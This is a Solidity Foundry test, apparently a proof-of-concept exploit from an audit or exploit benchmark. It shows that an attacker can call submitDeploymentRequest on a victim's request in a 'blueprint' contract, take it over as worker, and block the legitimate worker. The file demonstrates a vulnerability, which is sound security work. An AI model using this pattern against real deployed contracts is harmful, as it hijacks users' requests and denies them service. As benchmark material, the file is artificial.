// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xB0B);
        address attacker = address(0xA77AC);
        address legitWorker = workerAddress;
        uint256 tokenId = 1;

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, tokenId);

        vm.prank(victim);
        blueprint.createAgentWithNFT(projectId, "proposal", address(0), "server", tokenId);
        bytes32 victimRequestID = blueprint.getLatestDeploymentRequestID(victim);

        bytes32 probeProjectId = keccak256("probe-project");
        address probeUser = address(0xCAFE);
        vm.prank(probeUser);
        blueprint.createProjectIDAndDeploymentRequest(probeProjectId, "probeProposal", "probeServer");
        bytes32 probeRequestID = blueprint.getLatestDeploymentRequestID(probeUser);

        vm.startPrank(legitWorker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", probeProjectId, probeRequestID)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legitimate submit failed before attack");

        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, victimRequestID);

        (, address deployWorkerAddr) = blueprint.requestDeploymentStatus(victimRequestID);
        assertEq(deployWorkerAddr, attacker, "attacker did not claim victim request");

        vm.startPrank(legitWorker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId, victimRequestID)
        );
        vm.stopPrank();
        assertFalse(okAfter, "operation still works");
    }
}
